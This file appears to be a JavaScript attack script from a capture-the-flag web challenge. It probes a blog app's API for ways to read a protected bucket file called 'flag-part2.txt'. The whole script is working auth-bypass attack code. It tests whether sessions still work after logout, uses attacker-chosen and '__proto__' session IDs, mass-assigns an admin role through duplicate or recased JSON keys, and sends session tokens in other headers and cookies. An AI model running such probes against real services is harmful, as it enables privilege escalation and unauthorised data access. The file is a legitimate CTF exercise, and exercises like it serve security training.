import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const sidOf = r => (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
const raw = s => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: s });
const J = o => JSON.stringify(o);
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, 'TEXT'])[1];

async function state(tag, sid) {
  if (!sid) { console.log(`  [${tag}] no sid`); return; }
  const me = await req('/api/me', { sid });
  const cos = await req(`/cos/${B}/flag-part2.txt`, { sid });
  console.log(`  [${tag}] sid=${sid}  me=${me.status} ${me.text.replace(/\s+/g, '')}  cos=${cos.status} ${code(cos.text)}`);
  if (cos.status === 200) console.log('  !!!!! FLAG PART2:', cos.text);
  return { me, cos };
}

// ================= 1. logout semantics =================
console.log('=== 1) logout semantics ===');

// 1a: logout with bogus sid + a body carrying admin fields, then reuse that sid
const bogus = 'f'.repeat(32);
let r = await req('/api/logout', { method: 'POST', sid: bogus, body: J({ username: 'admin', role: 'admin', user: 'admin' }) });
console.log('1a logout(bogus sid + admin body):', r.status, r.text, 'setcookie=', r.headers['set-cookie'] || '-');
await state('1a after logout', bogus);

// 1b: logout with NO cookie at all + admin body
r = await req('/api/logout', { method: 'POST', body: J({ username: 'admin', role: 'admin' }) });
console.log('1b logout(no cookie + admin body):', r.status, r.text, 'setcookie=', r.headers['set-cookie'] || '-');
const sc1b = sidOf(r);
if (sc1b) await state('1b issued', sc1b);

// 1c: register a guest, logout it, then reuse its sid
const u = 'lg' + Math.random().toString(36).slice(2, 8);
let reg = await req('/api/register', raw(J({ username: u, password: 'p' })));
const gsid = sidOf(reg);
console.log('1c register:', reg.status, reg.text, 'sid=', gsid);
await state('1c before logout', gsid);
r = await req('/api/logout', { method: 'POST', sid: gsid });
console.log('1c logout:', r.status, r.text, 'setcookie=', r.headers['set-cookie'] || '-');
await state('1c after logout', gsid);
const sc1c = sidOf(r);
if (sc1c) await state('1c logout-issued', sc1c);

// 1d: logout with sid=__proto__ then me(__proto__)
r = await req('/api/logout', { method: 'POST', sid: '__proto__' });
console.log('1d logout(sid=__proto__):', r.status, r.text);
await state('1d __proto__', '__proto__');

// 1e: after logout, can the same username be re-registered? (does logout delete the user?)
reg = await req('/api/register', raw(J({ username: u, password: 'p2' })));
console.log('1e re-register same name after logout:', reg.status, reg.text);

// ================= 2. sid supplied in body =================
console.log('\n=== 2) client-chosen sid in body ===');
const chosen = 'a'.repeat(32);
r = await req('/api/login', raw(J({ username: 'admin', password: 'x', sid: chosen, session: chosen })));
console.log('login(admin,wrong pw,body sid):', r.status, r.text, 'sid=', sidOf(r));
r = await req('/api/register', raw(J({ username: 'sb' + Math.random().toString(36).slice(2, 7), password: 'p', sid: chosen, session: chosen, sessionId: chosen })));
console.log('register(body sid):', r.status, r.text, 'sid=', sidOf(r));
await state('chosen sid', chosen);

// ================= 3. mass-assign role across register/login once more, but with role AFTER username to rule out order =================
console.log('\n=== 3) role field order / duplicate keys ===');
const n1 = 'ro' + Math.random().toString(36).slice(2, 7);
for (const body of [
  `{"role":"admin","username":"${n1}a","password":"p"}`,
  `{"username":"${n1}b","password":"p","role":"admin"}`,
  `{"username":"${n1}c","password":"p","Role":"admin"}`,
  `{"username":"${n1}d","password":"p","ROLE":"admin"}`,
  `{"username":"${n1}e","password":"p","role":"admin","role":"guest"}`,
  `{"username":"${n1}f","password":"p","role":"guest","role":"admin"}`,
]) {
  const rr = await req('/api/register', raw(body));
  const s = sidOf(rr);
  const me = s ? await req('/api/me', { sid: s }) : null;
  console.log(`  ${body.slice(0, 70).padEnd(72)} -> ${rr.status} ${me ? me.text.replace(/\s+/g, '') : ''}`);
}

// ================= 4. does /cos accept a session in other carriers? =================
console.log('\n=== 4) valid guest sid in other carriers on /cos ===');
const g2 = (await req('/api/register', raw(J({ username: 'cr' + Math.random().toString(36).slice(2, 7), password: 'p' }))));
const g2sid = sidOf(g2);
for (const [tag, headers] of [
  ['X-Session-Id', { 'X-Session-Id': g2sid }],
  ['X-Sid', { 'X-Sid': g2sid }],
  ['Authorization-sid', { Authorization: g2sid }],
  ['Authorization-Bearer', { Authorization: 'Bearer ' + g2sid }],
  ['X-Auth-Token', { 'X-Auth-Token': g2sid }],
  ['X-Token', { 'X-Token': g2sid }],
  ['Cookie-other-name', { Cookie: 'session=' + g2sid }],
  ['Cookie-sid-upper', { Cookie: 'SID=' + g2sid }],
  ['Cookie-sid+admin', { Cookie: 'sid=' + g2sid + '; role=admin' }],
]) {
  const c = await req(`/cos/${B}/flag-part2.txt`, { headers, sid: headers.Cookie ? undefined : undefined });
  console.log(`  ${tag.padEnd(24)} -> ${c.status} ${code(c.text)}`);
}
